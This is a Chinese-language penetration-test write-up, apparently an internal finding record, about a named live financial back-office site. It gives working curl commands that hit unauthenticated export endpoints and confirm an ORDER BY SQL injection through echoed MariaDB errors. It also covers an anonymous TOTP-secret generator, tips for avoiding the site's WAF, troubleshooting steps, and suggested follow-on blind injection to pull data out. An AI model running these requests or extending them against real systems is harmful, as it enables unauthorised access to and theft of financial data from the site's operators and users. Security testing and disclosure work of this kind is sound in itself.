# Liyoc /main/sspc/ 导出接口零鉴权执行 SQL + ORDER BY 参数直拼回显 MariaDB 1064

来源：task#238 / finding_id=3261（confirmed，medium；同 finding 另含 g-auth-gen.php 匿名生成 TOTP 密钥）
实例：https://my.liyoc.com（Apache + PHP；`/main/` 为源码/工具目录，见 kb#28776）

## 1. 前置条件
- 目标为 Liyoc 资金后台，`/main/sspc/` 下存在 `sspc-fza-*-*.php` 一族导出接口（withdrawals / deposits 等）。
- **零账号 / 零 Cookie / 零 Session**（这些导出接口没有挂登录校验）。
- 请求体是 DataTables 服务端模式的 JSON：`columns[i][data]`、`order[i][column]`、`order[i][dir]`、`start`、`length`。
- 必须 `curl -sk --noproxy '*'` 直连（该站对连续请求敏感，串行 ≥2s）。

## 2. 主判据：ORDER BY 列名/方向可控 + 报错原文回显
```bash
H='https://my.liyoc.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -A "$UA" -X POST "$H/main/sspc/sspc-fza-withdrawals.php" \
  -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode 'draw=1' \
  --data-urlencode 'start=0' \
  --data-urlencode 'length=10' \
  --data-urlencode 'columns[0][data]=withdrawal_uid' \
  --data-urlencode 'columns[0][name]=' \
  --data-urlencode 'columns[0][searchable]=true' \
  --data-urlencode 'columns[0][orderable]=true' \
  --data-urlencode 'columns[0][search][value]=' \
  --data-urlencode 'columns[0][search][regex]=false' \
  --data-urlencode 'order[0][column]=0' \
  --data-urlencode 'order[0][dir]=asc' \
  -D exp.hdr -o exp.json
head -c 600 exp.json
```

命中（本环境实测）：
```json
{"error":"...SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax; ... near 'ORDER BY `withdrawal_uid` ASC ...' at line 1"}
```
`order[0][dir]` 改成 `desc` → 回显里出现 `ORDER BY \`withdrawal_uid\` DESC`（逐字体现方向可控）。

## 3. 阳性/阴性对照（必做）
| 请求 | 期望 | 含义 |
|---|---|---|
| `POST /main/sspc/sspc-fza-withdrawals.php` + 上述 DataTables 参数 | 200 + MariaDB 1064 原文 | 接口活着、参数进了 SQL 的 ORDER BY |
| `order[0][dir]=desc` | 回显变 DESC | 验证「方向由我控制」而非固定报错 |
| 换 `columns[0][data]=<不存在列>` | 回显 `Unknown column` 类 | 验证「列名也进了 SQL」 |
| 同目录 5 个 excel 导出接口（`*-excel.php` 等）同参数 | 200 + `[]` | 说明这批接口都无鉴权（返回空集也已是执行成功） |
| `POST /main/modal-content.php`（业务接口） | `{"success":false,"message":"Unauthorized"}` | 阴性对照：站内其它接口**确有**鉴权 ⇒ 本条是导出接口漏挂，不是全站裸奔 |

## 4. 附带面：g-auth-gen.php 匿名生成 TOTP 密钥
```bash
curl -sk --noproxy '*' -A "$UA" -D - "$H/main/misc-functions/g-auth-gen.php" -o totp.html
grep -oE 'otpauth://[^"<]+' totp.html | head; wc -c totp.html
```
命中：200 / 约 383B，每次刷新返回**新的** base32 secret 与 `otpauth://totp/Liyoc:dev2@beespoint.com?...`
⇒ 任何人可反复生成绑定到站方开发邮箱的 TOTP 密钥（本例后续 verify 未成功，未取得有效二次验证码，故只作附带记录）。

## 5. 判据汇总（三条）
1. 零凭据 POST 导出接口 → 200 且返回 MariaDB 报错原文（含 SQLSTATE/1064）；
2. `order[0][dir]` 变化在报错里逐字体现（asc→desc）；
3. 同站业务接口返回 `Unauthorized` 作反向对照。

## 6. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 + `[]` | 参数名不对（DataTables 要 `columns[i][data]` 这种嵌套名，不是 `columns=...`），或该导出接口返回空集 |
| 200 + HTML 登录页 | 打错前缀（应是 `/main/sspc/`，不是站根） |
| 404 | 该接口名不存在；先从 `/main/sspc/` 目录索引（kb#28776）取真实文件名 |
| 429/连接被断 | 该站 WAF 对连发敏感；串行 ≥2s，别并发 |
| 000 / 空 | 没加 `--noproxy '*'` |

## 7. 影响与边界（如实）
- 成立：零认证访问资金后台导出接口，且 `order[...]` / `columns[...]` 直拼 SQL → 已确认**报错回显 + 列名/方向可控**（信息泄露与注入面）。
- **未做**：未做数据外带（未构造 UNION/布尔盲注取数），因此不能宣称"拖库"；本条定性为"未授权执行 SQL + ORDER BY 注入点 + 库结构泄露"。
- 后续可打：以报错为 oracle 逐字符盲注、或找同族不带报错抑制的接口。